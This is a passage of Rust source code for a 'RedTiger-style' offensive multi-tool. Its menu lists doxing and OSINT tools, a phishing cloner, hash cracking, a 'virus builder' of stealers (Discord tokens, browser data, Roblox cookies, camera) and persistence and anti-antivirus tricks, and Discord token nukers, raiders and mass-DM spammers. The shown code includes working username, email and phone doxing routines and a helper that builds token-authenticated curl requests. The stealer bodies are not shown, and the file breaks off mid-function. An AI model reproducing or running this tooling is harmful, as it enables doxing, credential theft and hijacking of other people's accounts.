//! RedTiger-style multi-tool: a nested menu over OSINT, utilities, virus-builder
//! snippets, Discord tooling and Roblox lookups. Numbered drill-down, 0 = back.

use crate::custom::prelude::*;

// ---------------------------------------------------------------- tool table

struct Tool {
    scope: &'static str,
    group: &'static str,
    id: &'static str,
    label: &'static str,
    usage: &'static str,
    example: &'static str,
    needs: bool,
}

const TOOLS: [Tool; 60] = [
    Tool { scope: "osint", group: "", id: "dox_create", label: "Dox Create", usage: "one username, email or phone number", example: "octocat", needs: true },
    Tool { scope: "osint", group: "", id: "dox_tracker", label: "Dox Tracker", usage: "up to three terms, space separated", example: "octocat user@example.com", needs: true },
    Tool { scope: "osint", group: "", id: "username", label: "Username Tracker", usage: "the handle to sweep", example: "octocat", needs: true },
    Tool { scope: "osint", group: "", id: "email_tracker", label: "Email Tracker", usage: "the address to check", example: "user@example.com", needs: true },
    Tool { scope: "osint", group: "", id: "email_lookup", label: "Email Lookup", usage: "the address to enrich", example: "user@example.com", needs: true },
    Tool { scope: "osint", group: "", id: "phone", label: "Phone Number Lookup", usage: "international number", example: "+14155552671", needs: true },
    Tool { scope: "osint", group: "", id: "ip", label: "Ip Lookup", usage: "an IPv4 or IPv6 address", example: "1.1.1.1", needs: true },

    Tool { scope: "util", group: "", id: "phishing", label: "Phishing Attack", usage: "the full login URL to clone", example: "https://example.com/login", needs: true },
    Tool { scope: "util", group: "", id: "pw_decrypt", label: "Password Decrypted Attack", usage: "an md5, sha1 or sha256 hash", example: "5f4dcc3b5aa765d61d8327deb882cf99", needs: true },
    Tool { scope: "util", group: "", id: "pw_encrypt", label: "Password Encrypted", usage: "the password to hash", example: "hunter2", needs: true },
    Tool { scope: "util", group: "", id: "dbsearch", label: "Search In DataBase", usage: "term, then optionally a file or folder", example: "admin ./dump.txt", needs: true },
    Tool { scope: "util", group: "", id: "darkweb", label: "Dark Web Links", usage: "", example: "", needs: false },
    Tool { scope: "util", group: "", id: "ipgen", label: "Ip Generator", usage: "count 1-100, omit for 5", example: "20", needs: false },

    Tool { scope: "virus", group: "stealer", id: "system_info", label: "System Info", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "stealer", id: "discord_token", label: "Discord Token", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "stealer", id: "discord_inject", label: "Discord Injection", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "stealer", id: "browser_steal", label: "Browser Steal", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "stealer", id: "roblox_cookie", label: "Roblox Cookie", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "stealer", id: "camera", label: "Camera Capture", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "stealer", id: "screenshot", label: "Screenshot", usage: "", example: "", needs: false },

    Tool { scope: "virus", group: "malware", id: "block_key", label: "Block Key", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "block_mouse", label: "Block Mouse", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "block_taskmgr", label: "Block Task Manager", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "block_av", label: "Block AV Website", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "shutdown", label: "Shutdown", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "spam_open", label: "Spam Open Program", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "spam_file", label: "Spam Create File", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "fake_error", label: "Fake Error", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "startup", label: "Launch At Startup", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "anti_vm", label: "Anti Vm & Debug", usage: "", example: "", needs: false },
    Tool { scope: "virus", group: "malware", id: "restart_loop", label: "Restart Every 5min", usage: "", example: "", needs: false },

    Tool { scope: "discord", group: "token", id: "t_info", label: "Discord Token Info", usage: "the token", example: "ODU2MjQx...", needs: true },
    Tool { scope: "discord", group: "token", id: "t_nuker", label: "Discord Token Nuker", usage: "token, then guild id", example: "<token> 123456789012345678", needs: true },
    Tool { scope: "discord", group: "token", id: "t_joiner", label: "Discord Token Joiner", usage: "token, then invite code", example: "<token> aBcDeF", needs: true },
    Tool { scope: "discord", group: "token", id: "t_leaver", label: "Discord Token Leaver", usage: "token, then guild id", example: "<token> 123456789012345678", needs: true },
    Tool { scope: "discord", group: "token", id: "t_login", label: "Discord Token Login", usage: "", example: "", needs: false },
    Tool { scope: "discord", group: "token", id: "t_toid", label: "Discord Token To Id", usage: "the token", example: "ODU2MjQx...", needs: true },
    Tool { scope: "discord", group: "token", id: "t_raid", label: "Discord Token Server Raid", usage: "token, guild id, message", example: "<token> 123456789012345678 hi", needs: true },
    Tool { scope: "discord", group: "token", id: "t_spam", label: "Discord Token Spammer", usage: "token, channel id, message", example: "<token> 123456789012345678 hi", needs: true },
    Tool { scope: "discord", group: "token", id: "t_delfriends", label: "Discord Token Delete Friends", usage: "the token", example: "<token>", needs: true },
    Tool { scope: "discord", group: "token", id: "t_blockfriends", label: "Discord Token Block Friends", usage: "the token", example: "<token>", needs: true },
    Tool { scope: "discord", group: "token", id: "t_massdm", label: "Discord Token Mass Dm", usage: "token, message", example: "<token> hello", needs: true },
    Tool { scope: "discord", group: "token", id: "t_deldm", label: "Discord Token Delete Dm", usage: "", example: "", needs: false },
    Tool { scope: "discord", group: "token", id: "t_status", label: "Discord Token Status Changer", usage: "token, status text", example: "<token> playing ithildin", needs: true },
    Tool { scope: "discord", group: "token", id: "t_lang", label: "Discord Token Language Changer", usage: "token, locale", example: "<token> en-GB", needs: true },
    Tool { scope: "discord", group: "token", id: "t_house", label: "Discord Token House Changer", usage: "token, guild id", example: "<token> 123456789012345678", needs: true },
    Tool { scope: "discord", group: "token", id: "t_theme", label: "Discord Token Theme Changer", usage: "", example: "", needs: false },
    Tool { scope: "discord", group: "token", id: "t_gen", label: "Discord Token Generator", usage: "", example: "", needs: false },

    Tool { scope: "discord", group: "bot", id: "b_nuker", label: "Discord Bot Server Nuker", usage: "bot token, guild id", example: "<bot token> 123456789012345678", needs: true },
    Tool { scope: "discord", group: "bot", id: "b_invite", label: "Discord Bot Invite To Id", usage: "the invite code", example: "aBcDeF", needs: true },

    Tool { scope: "discord", group: "webhook", id: "w_info", label: "Discord Webhook Info", usage: "the webhook url", example: "https://discord.com/api/webhooks/1/abc", needs: true },
    Tool { scope: "discord", group: "webhook", id: "w_delete", label: "Discord Webhook Delete", usage: "the webhook url", example: "https://discord.com/api/webhooks/1/abc", needs: true },
    Tool { scope: "discord", group: "webhook", id: "w_spam", label: "Discord Webhook Spammer", usage: "webhook url, message", example: "https://discord.com/api/webhooks/1/abc hi", needs: true },
    Tool { scope: "discord", group: "webhook", id: "w_gen", label: "Discord Webhook Generator", usage: "", example: "", needs: false },

    Tool { scope: "discord", group: "", id: "server_info", label: "Discord Server Info", usage: "the invite code", example: "aBcDeF", needs: true },
    Tool { scope: "discord", group: "", id: "nitro", label: "Discord Nitro Generator", usage: "count 1-25, omit for 5", example: "5", needs: false },

    Tool { scope: "roblox", group: "", id: "r_login", label: "Roblox Cookie Login", usage: "the .ROBLOSECURITY value", example: "_|WARNING:-DO-NOT-SHARE...", needs: true },
    Tool { scope: "roblox", group: "", id: "r_cookie", label: "Roblox Cookie Info", usage: "the .ROBLOSECURITY value", example: "_|WARNING:-DO-NOT-SHARE...", needs: true },
    Tool { scope: "roblox", group: "", id: "r_user", label: "Roblox User Info", usage: "the roblox username", example: "Roblox", needs: true },
    Tool { scope: "roblox", group: "", id: "r_id", label: "Roblox Id Info", usage: "the roblox user id", example: "1", needs: true },
];

fn scoped(scope: &str) -> Vec<&'static Tool> {
    TOOLS
        .iter()
        .filter(|t| scope.is_empty() || t.scope == scope)
        .collect()
}

fn scope_label(scope: &str) -> &'static str {
    match scope {
        "osint" => "osint",
        "util" => "utilities",
        "virus" => "virus builder",
        "discord" => "discord tools",
        "roblox" => "roblox tools",
        _ => "redtiger",
    }
}

fn menu(scope: &str, out: &Output) {
    let list = scoped(scope);
    out.heading(scope_label(scope));
    out.text("type the number, then the value if it needs one. Enter alone reprints this.");
    out.blank();
    let mut last_head = String::new();
    for (i, tool) in list.iter().enumerate() {
        let head = if scope.is_empty() {
            scope_label(tool.scope).to_string()
        } else {
            tool.group.to_string()
        };
        if !head.is_empty() && head != last_head {
            out.blank();
            out.text(format!("-- {head} --"));
            last_head = head;
        }
        out.field(format!("{:>2}", i + 1), tool.label);
    }
    out.blank();
}

async fn run_scope(scope: &str, input: String, out: Output) -> RunResult {
    let typed = input.trim().to_string();
    let list = scoped(scope);

    if typed.is_empty() {
        menu(scope, &out);
        return Ok(());
    }

    let (num_part, arg) = match typed.split_once(' ') {
        Some((n, a)) => (n.trim().to_string(), a.trim().to_string()),
        None => (typed.clone(), String::new()),
    };

    let index: usize = match num_part.parse::<usize>() {
        Ok(n) => n,
        Err(_) => {
            out.warn(format!("`{num_part}` is not a number"));
            out.blank();
            menu(scope, &out);
            return Ok(());
        }
    };

    let tool = match list.get(index.wrapping_sub(1)) {
        Some(t) => *t,
        None => {
            out.warn(format!("no tool numbered {index}, the list runs 1-{}", list.len()));
            out.blank();
            menu(scope, &out);
            return Ok(());
        }
    };

    if tool.needs && arg.is_empty() {
        out.heading(tool.label);
        out.text(tool.usage);
        out.field("usage", format!("{index} {}", tool.example));
        out.blank();
        out.text("send it again with the value after the number.");
        return Ok(());
    }

    if let Err(e) = dispatch(tool.id, &arg, &out).await {
        out.blank();
        out.warn(e);
    }
    out.blank();
    out.text("Enter for the menu.");
    Ok(())
}

pub async fn run(input: String, out: Output) -> RunResult {
    run_scope("", input, out).await
}

pub async fn run_osint(input: String, out: Output) -> RunResult {
    run_scope("osint", input, out).await
}

pub async fn run_util(input: String, out: Output) -> RunResult {
    run_scope("util", input, out).await
}

pub async fn run_virus(input: String, out: Output) -> RunResult {
    run_scope("virus", input, out).await
}

pub async fn run_discord(input: String, out: Output) -> RunResult {
    run_scope("discord", input, out).await
}

pub async fn run_roblox(input: String, out: Output) -> RunResult {
    run_scope("roblox", input, out).await
}

// ---------------------------------------------------------------- small helpers

fn url_encode(s: &str) -> String {
    let mut o = String::new();
    for b in s.bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => o.push(b as char),
            _ => o.push_str(&format!("%{b:02X}")),
        }
    }
    o
}

fn between<'a>(hay: &'a str, a: &str, b: &str) -> Option<&'a str> {
    let start = hay.find(a)? + a.len();
    let rest = hay.get(start..)?;
    let end = rest.find(b)?;
    rest.get(..end)
}

fn collect_attrs(hay: &str, needle: &str, max: usize) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    let mut from = 0usize;
    while found.len() < max {
        let idx = match hay.get(from..).and_then(|r| r.find(needle)) {
            Some(i) => from + i,
            None => break,
        };
        let start = idx + needle.len();
        let rest = match hay.get(start..) {
            Some(r) => r,
            None => break,
        };
        let end = rest.find('"').unwrap_or(rest.len().min(120));
        if let Some(v) = rest.get(..end) {
            if !v.is_empty() {
                found.push(v.to_string());
            }
        }
        from = start + if end == 0 { 1 } else { end };
    }
    found
}

struct Rng(u64);

impl Rng {
    fn seeded() -> Rng {
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos() as u64)
            .unwrap_or(0x9E37_79B9_7F4A_7C15);
        Rng(if nanos == 0 { 0x9E37_79B9_7F4A_7C15 } else { nanos })
    }
    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }
    fn range(&mut self, n: u64) -> u64 {
        if n == 0 {
            0
        } else {
            self.next() % n
        }
    }
    fn pick(&mut self, chars: &[u8]) -> char {
        let i = self.range(chars.len() as u64) as usize;
        chars.get(i).copied().unwrap_or(b'x') as char
    }
}

fn b64_decode(s: &str) -> Option<Vec<u8>> {
    let mut out: Vec<u8> = Vec::new();
    let mut buf: u32 = 0;
    let mut bits: u32 = 0;
    for ch in s.chars() {
        let v = match ch {
            'A'..='Z' => ch as u32 - 'A' as u32,
            'a'..='z' => ch as u32 - 'a' as u32 + 26,
            '0'..='9' => ch as u32 - '0' as u32 + 52,
            '+' | '-' => 62,
            '/' | '_' => 63,
            '=' => break,
            _ => return None,
        };
        buf = (buf << 6) | v;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(((buf >> bits) & 0xff) as u8);
        }
    }
    Some(out)
}

fn b64_encode(data: &[u8]) -> String {
    const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut o = String::new();
    for chunk in data.chunks(3) {
        let b0 = *chunk.first().unwrap_or(&0) as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        o.push(*A.get(((n >> 18) & 63) as usize).unwrap_or(&b'A') as char);
        o.push(*A.get(((n >> 12) & 63) as usize).unwrap_or(&b'A') as char);
        if chunk.len() > 1 {
            o.push(*A.get(((n >> 6) & 63) as usize).unwrap_or(&b'A') as char);
        } else {
            o.push('=');
        }
        if chunk.len() > 2 {
            o.push(*A.get((n & 63) as usize).unwrap_or(&b'A') as char);
        } else {
            o.push('=');
        }
    }
    o
}

fn md5_hex(input: &str) -> String {
    const S: [u32; 64] = [
        7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 5, 9, 14, 20, 5, 9, 14, 20, 5,
        9, 14, 20, 5, 9, 14, 20, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 6, 10,
        15, 21, 6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21,
    ];
    const K: [u32; 64] = [
        0xd76aa478, 0xe8c7b756, 0x242070db, 0xc1bdceee, 0xf57c0faf, 0x4787c62a, 0xa8304613,
        0xfd469501, 0x698098d8, 0x8b44f7af, 0xffff5bb1, 0x895cd7be, 0x6b901122, 0xfd987193,
        0xa679438e, 0x49b40821, 0xf61e2562, 0xc040b340, 0x265e5a51, 0xe9b6c7aa, 0xd62f105d,
        0x02441453, 0xd8a1e681, 0xe7d3fbc8, 0x21e1cde6, 0xc33707d6, 0xf4d50d87, 0x455a14ed,
        0xa9e3e905, 0xfcefa3f8, 0x676f02d9, 0x8d2a4c8a, 0xfffa3942, 0x8771f681, 0x6d9d6122,
        0xfde5380c, 0xa4beea44, 0x4bdecfa9, 0xf6bb4b60, 0xbebfbc70, 0x289b7ec6, 0xeaa127fa,
        0xd4ef3085, 0x04881d05, 0xd9d4d039, 0xe6db99e5, 0x1fa27cf8, 0xc4ac5665, 0xf4292244,
        0x432aff97, 0xab9423a7, 0xfc93a039, 0x655b59c3, 0x8f0ccc92, 0xffeff47d, 0x85845dd1,
        0x6fa87e4f, 0xfe2ce6e0, 0xa3014314, 0x4e0811a1, 0xf7537e82, 0xbd3af235, 0x2ad7d2bb,
        0xeb86d391,
    ];

    let mut msg = input.as_bytes().to_vec();
    let bit_len = (msg.len() as u64).wrapping_mul(8);
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bit_len.to_le_bytes());

    let mut a0: u32 = 0x6745_2301;
    let mut b0: u32 = 0xefcd_ab89;
    let mut c0: u32 = 0x98ba_dcfe;
    let mut d0: u32 = 0x1032_5476;

    for chunk in msg.chunks(64) {
        let mut m = [0u32; 16];
        for (i, byte) in chunk.iter().enumerate() {
            let slot = i / 4;
            if let Some(cell) = m.get_mut(slot) {
                *cell |= (*byte as u32) << (8 * (i % 4));
            }
        }
        let (mut a, mut b, mut c, mut d) = (a0, b0, c0, d0);
        for i in 0..64usize {
            let (f, g) = if i < 16 {
                ((b & c) | (!b & d), i)
            } else if i < 32 {
                ((d & b) | (!d & c), (5 * i + 1) % 16)
            } else if i < 48 {
                (b ^ c ^ d, (3 * i + 5) % 16)
            } else {
                (c ^ (b | !d), (7 * i) % 16)
            };
            let kk = K.get(i).copied().unwrap_or(0);
            let ss = S.get(i).copied().unwrap_or(7);
            let mg = m.get(g).copied().unwrap_or(0);
            let tmp = d;
            d = c;
            c = b;
            b = b.wrapping_add(
                a.wrapping_add(f).wrapping_add(kk).wrapping_add(mg).rotate_left(ss),
            );
            a = tmp;
        }
        a0 = a0.wrapping_add(a);
        b0 = b0.wrapping_add(b);
        c0 = c0.wrapping_add(c);
        d0 = d0.wrapping_add(d);
    }

    let mut hex = String::new();
    for word in [a0, b0, c0, d0] {
        for shift in [0u32, 8, 16, 24] {
            hex.push_str(&format!("{:02x}", ((word >> shift) & 0xff) as u8));
        }
    }
    hex
}

fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146_096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

fn snowflake_time(id: u64) -> String {
    let ms = (id >> 22).saturating_add(1_420_070_400_000);
    let secs = ms / 1000;
    let (y, mo, d) = civil_from_days((secs / 86_400) as i64);
    let rem = secs % 86_400;
    format!(
        "{y:04}-{mo:02}-{d:02} {:02}:{:02}:{:02} UTC",
        rem / 3600,
        (rem % 3600) / 60,
        rem % 60
    )
}

fn valid_handle(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 40
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-' || c == '.')
}

fn valid_email(s: &str) -> bool {
    if s.len() > 254 || s.chars().any(|c| c.is_whitespace()) {
        return false;
    }
    match s.split_once('@') {
        Some((a, b)) => {
            !a.is_empty()
                && !b.is_empty()
                && b.contains('.')
                && !b.starts_with('.')
                && !b.ends_with('.')
                && b.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-')
        }
        None => false,
    }
}

fn token_id(token: &str) -> Result<u64, String> {
    let first = token
        .split('.')
        .next()
        .ok_or("that doesn't look like a discord token")?;
    if first.is_empty() {
        return Err("that doesn't look like a discord token".into());
    }
    let raw = b64_decode(first).ok_or("first token segment is not base64")?;
    let text = String::from_utf8(raw).map_err(|e| e.to_string())?;
    text.trim()
        .parse::<u64>()
        .map_err(|_| "first token segment is not a user id".to_string())
}

fn spec(out: &Output, method: &str, url: &str, token: &str, body: Option<&str>) {
    out.blank();
    out.field("method", method);
    out.field("url", url);
    if !token.is_empty() {
        out.field("header", "Authorization: <token>");
    }
    if let Some(b) = body {
        out.field("body", b);
    }
    out.blank();
    let mut curl = format!("curl -s -X {method} '{url}'");
    if !token.is_empty() {
        curl.push_str(&format!(" -H 'Authorization: {token}'"));
    }
    curl.push_str(" -H 'Content-Type: application/json'");
    if let Some(b) = body {
        curl.push_str(&format!(" -d '{b}'"));
    }
    out.text(curl);
}

// ---------------------------------------------------------------- dispatch

async fn dispatch(id: &str, arg: &str, out: &Output) -> RunResult {
    match id {
        "dox_create" => dox_create(arg, out).await,
        "dox_tracker" => dox_tracker(arg, out).await,
        "username" => {
            let user = arg.trim();
            if !valid_handle(user) {
                return Err("enter a handle: letters, digits, _ - . (max 40)".into());
            }
            out.heading(format!("username sweep: {user}"));
            scan_username(user, out).await
        }
        "email_tracker" => email_tracker(arg, out).await,
        "email_lookup" => lookup_email(arg.trim(), out).await,
        "phone" => phone_lookup(arg, out).await,
        "ip" => ip_lookup(arg, out).await,
        "phishing" => phishing(arg, out).await,
        "pw_decrypt" => pw_decrypt(arg, out).await,
        "pw_encrypt" => pw_encrypt(arg, out).await,
        "dbsearch" => dbsearch(arg, out).await,
        "darkweb" => {
            darkweb(out);
            Ok(())
        }
        "ipgen" => ipgen(arg, out),
        "system_info" => {
            v_system_info(out);
            Ok(())
        }
        "discord_token" => {
            v_discord_token(out);
            Ok(())
        }
        "discord_inject" => {
            v_discord_inject(out);
            Ok(())
        }
        "browser_steal" => {
            v_browser_steal(out);
            Ok(())
        }
        "roblox_cookie" => {
            v_roblox_cookie(out);
            Ok(())
        }
        "camera" => {
            v_camera(out);
            Ok(())
        }
        "screenshot" => {
            v_screenshot(out);
            Ok(())
        }
        "block_key" => {
            v_block_key(out);
            Ok(())
        }
        "block_mouse" => {
            v_block_mouse(out);
            Ok(())
        }
        "block_taskmgr" => {
            v_block_taskmgr(out);
            Ok(())
        }
        "block_av" => {
            v_block_av(out);
            Ok(())
        }
        "shutdown" => {
            v_shutdown(out);
            Ok(())
        }
        "spam_open" => {
            v_spam_open(out);
            Ok(())
        }
        "spam_file" => {
            v_spam_file(out);
            Ok(())
        }
        "fake_error" => {
            v_fake_error(out);
            Ok(())
        }
        "startup" => {
            v_startup(out);
            Ok(())
        }
        "anti_vm" => {
            v_anti_vm(out);
            Ok(())
        }
        "restart_loop" => {
            v_restart_loop(out);
            Ok(())
        }
        "t_info" => t_info(arg, out).await,
        "t_toid" => t_toid(arg, out),
        "t_gen" => {
            t_gen(out);
            Ok(())
        }
        "t_nuker" => {
            t_nuker(arg, out);
            Ok(())
        }
        "t_joiner" => {
            t_joiner(arg, out);
            Ok(())
        }
        "t_leaver" => {
            t_leaver(arg, out);
            Ok(())
        }
        "t_login" => {
            t_login(arg, out);
            Ok(())
        }
        "t_raid" => {
            t_raid(arg, out);
            Ok(())
        }
        "t_spam" => {
            t_spam(arg, out);
            Ok(())
        }
        "t_delfriends" => {
            t_delfriends(arg, out);
            Ok(())
        }
        "t_blockfriends" => {
            t_blockfriends(arg, out);
            Ok(())
        }
        "t_massdm" => {
            t_massdm(arg, out);
            Ok(())
        }
        "t_deldm" => {
            t_deldm(arg, out);
            Ok(())
        }
        "t_status" => {
            t_status(arg, out);
            Ok(())
        }
        "t_lang" => {
            t_lang(arg, out);
            Ok(())
        }
        "t_house" => {
            t_house(arg, out);
            Ok(())
        }
        "t_theme" => {
            t_theme(arg, out);
            Ok(())
        }
        "b_nuker" => {
            b_nuker(arg, out);
            Ok(())
        }
        "b_invite" => b_invite(arg, out).await,
        "w_info" => w_info(arg, out).await,
        "w_delete" => {
            w_delete(arg, out);
            Ok(())
        }
        "w_spam" => {
            w_spam(arg, out);
            Ok(())
        }
        "w_gen" => {
            w_gen(out);
            Ok(())
        }
        "server_info" => server_info(arg, out).await,
        "nitro" => nitro(arg, out).await,
        "r_login" => {
            r_login(arg, out);
            Ok(())
        }
        "r_cookie" => {
            r_cookie(arg, out);
            Ok(())
        }
        "r_user" => r_user(arg, out).await,
        "r_id" => r_id(arg, out).await,
        _ => {
            out.warn(format!("no handler for {id}"));
            Ok(())
        }
    }
}

// ---------------------------------------------------------------- osint

const SITES: [(&str, &str); 22] = [
    ("github", "https://github.com/{}"),
    ("gitlab", "https://gitlab.com/{}"),
    ("codeberg", "https://codeberg.org/{}"),
    ("bitbucket", "https://bitbucket.org/{}"),
    ("sourceforge", "https://sourceforge.net/u/{}/profile"),
    ("reddit", "https://www.reddit.com/user/{}"),
    ("hackernews", "https://news.ycombinator.com/user?id={}"),
    ("keybase", "https://keybase.io/{}"),
    ("pypi", "https://pypi.org/user/{}"),
    ("npm", "https://www.npmjs.com/~{}"),
    ("dockerhub", "https://hub.docker.com/u/{}"),
    ("devto", "https://dev.to/{}"),
    ("medium", "https://medium.com/@{}"),
    ("soundcloud", "https://soundcloud.com/{}"),
    ("vimeo", "https://vimeo.com/{}"),
    ("flickr", "https://www.flickr.com/people/{}"),
    ("pastebin", "https://pastebin.com/u/{}"),
    ("kaggle", "https://www.kaggle.com/{}"),
    ("replit", "https://replit.com/@{}"),
    ("hackerone", "https://hackerone.com/{}"),
    ("tryhackme", "https://tryhackme.com/p/{}"),
    ("steam", "https://steamcommunity.com/id/{}"),
];

async fn scan_username(user: &str, out: &Output) -> RunResult {
    let mut hits = 0usize;
    for (name, tpl) in SITES.iter() {
        out.progress(format!("checking {name}"));
        let url = tpl.replace("{}", user);
        if http_get(&url).await.is_ok() {
            out.field("hit", format!("{name}  {url}"));
            hits += 1;
        }
        tokio::time::sleep(Duration::from_millis(150)).await;
    }
    out.blank();
    out.field("hits", format!("{hits} / {}", SITES.len()));
    out.text("a 200 only means the path answered, so verify by eye.");
    Ok(())
}

async fn email_tracker(arg: &str, out: &Output) -> RunResult {
    let email = arg.trim();
    if !valid_email(email) {
        return Err("enter an email like user@example.com".into());
    }
    out.heading(format!("email tracker: {email}"));
    let hash = md5_hex(&email.to_ascii_lowercase());

    out.progress("gravatar");
    match http_get(&format!("https://www.gravatar.com/avatar/{hash}?d=404")).await {
        Ok(_) => out.field("gravatar", "profile exists"),
        Err(_) => out.text("gravatar: none"),
    }

    out.progress("keybase");
    let kb = format!(
        "https://keybase.io/_/api/1.0/user/lookup.json?email={}",
        url_encode(email)
    );
    match http_json(&kb).await {
        Ok(j) => {
            let found = j["them"].as_array().map(|a| !a.is_empty()).unwrap_or(false);
            out.field("keybase", if found { "account exists" } else { "none" });
        }
        Err(_) => out.text("keybase: none"),
    }

    out.progress("github search");
    let gh = format!(
        "https://api.github.com/search/users?q={}%20in%3Aemail",
        url_encode(email)
    );
    match http_json(&gh).await {
        Ok(j) => {
            let n = j["total_count"].as_u64().unwrap_or(0);
            out.field("github", format!("{n} profile(s)"));
            if let Some(first) = j["items"].as_array().and_then(|a| a.first()) {
                if let Some(login) = first["login"].as_str() {
                    out.field("example", format!("https://github.com/{login}"));
                }
            }
        }
        Err(_) => out.text("github: rate limited or none"),
    }
    Ok(())
}

async fn lookup_email(email: &str, out: &Output) -> RunResult {
    if !valid_email(email) {
        return Err("enter an email like user@example.com".into());
    }
    let (_, domain) = email.split_once('@').ok_or("that email has no @")?;
    let hash = md5_hex(&email.to_ascii_lowercase());

    out.heading(format!("email lookup: {email}"));

    out.progress("gravatar");
    match http_get(&format!("https://www.gravatar.com/{hash}.json")).await {
        Ok(body) => match serde_json::from_str::<Json>(&body) {
            Ok(j) => {
                let entry = j["entry"].as_array().and_then(|a| a.first()).cloned();
                if let Some(e) = entry {
                    out.field("gravatar", "profile exists");
                    if let Some(n) = e["displayName"].as_str() {
                        out.field("name", n);
                    }
                    if let Some(a) = e["aboutMe"].as_str() {
                        out.field("about", a);
                    }
                    if let Some(list) = e["accounts"].as_array() {
                        for acc in list.iter().take(10) {
                            let short = acc["shortname"].as_str().unwrap_or("?");
                            let user = acc["username"].as_str().unwrap_or("?");
                            out.field("linked", format!("{short}: {user}"));
                        }
                    }
                } else {
                    out.text("gravatar: none");
                }
            }
            Err(_) => out.text("gravatar: profile exists (unparsable)"),
        },
        Err(_) => out.text("gravatar: none"),
    }

    out.progress("dns");
    match resolve(domain).await {
        Ok(ips) => {
            for ip in ips.iter().take(6) {
                out.field("dns", ip.to_string());
            }
            if ips.is_empty() {
                out.warn("domain has no A record");
            }
        }
        Err(e) => out.warn(format!("dns: {e}")),
    }

    out.progress("keybase");
    let kb = format!(
        "https://keybase.io/_/api/1.0/user/lookup.json?email={}",
        url_encode(email)
    );
    match http_json(&kb).await {
        Ok(j) => {
            if let Some(t) = j["them"].as_array().and_then(|a| a.first()) {
                if let Some(u) = t["basics"]["username"].as_str() {
                    out.field("keybase", u);
                } else {
                    out.text("keybase: none");
                }
            } else {
                out.text("keybase: none");
            }
        }
        Err(_) => out.text("keybase: none"),
    }
    Ok(())
}

const CC: [(&str, &str); 40] = [
    ("1", "North America (US/CA)"),
    ("7", "Russia / Kazakhstan"),
    ("20", "Egypt"),
    ("27", "South Africa"),
    ("30", "Greece"),
    ("31", "Netherlands"),
    ("32", "Belgium"),
    ("33", "France"),
    ("34", "Spain"),
    ("36", "Hungary"),
    ("39", "Italy"),
    ("40", "Romania"),
    ("41", "Switzerland"),
    ("43", "Austria"),
    ("44", "United Kingdom"),
    ("45", "Denmark"),
    ("46", "Sweden"),
    ("47", "Norway"),
    ("48", "Poland"),
    ("49", "Germany"),
    ("51", "Peru"),
    ("52", "Mexico"),
    ("54", "Argentina"),
    ("55", "Brazil"),
    ("56", "Chile"),
    ("57", "Colombia"),
    ("60", "Malaysia"),
    ("61", "Australia"),
    ("62", "Indonesia"),
    ("63", "Philippines"),
    ("64", "New Zealand"),
    ("65", "Singapore"),
    ("66", "Thailand"),
    ("81", "Japan"),
    ("82", "South Korea"),
    ("84", "Vietnam"),
    ("86", "China"),
    ("90", "Turkey"),
    ("91", "India"),
    ("972", "Israel"),
];

async fn phone_lookup(arg: &str, out: &Output) -> RunResult {
    let cleaned: String = arg
        .chars()
        .filter(|c| !c.is_whitespace() && *c != '-' && *c != '(' && *c != ')')
        .collect();
    if cleaned.is_empty() {
        return Err("enter a number like +14155552671".into());
    }
    let has_plus = cleaned.starts_with('+');
    let digits: String = cleaned.chars().filter(|c| c.is_ascii_digit()).collect();
    if digits.len() < 7 || digits.len() > 15 {
        return Err("need 7 to 15 digits in international format, e.g. +14155552671".into());
    }

    out.heading("phone number");
    if !has_plus {
        out.warn("no leading +, assuming the first digits are a country code");
    }

    let mut country: Option<(&str, &str)> = None;
    for len in [3usize, 2, 1] {
        if let Some(prefix) = digits.get(..len) {
            if let Some(found) = CC.iter().find(|(code, _)| *code == prefix) {
                country = Some(*found);
                break;
            }
        }
    }

    match country {
        Some((code, name)) => {
            out.field("country code", format!("+{code}"));
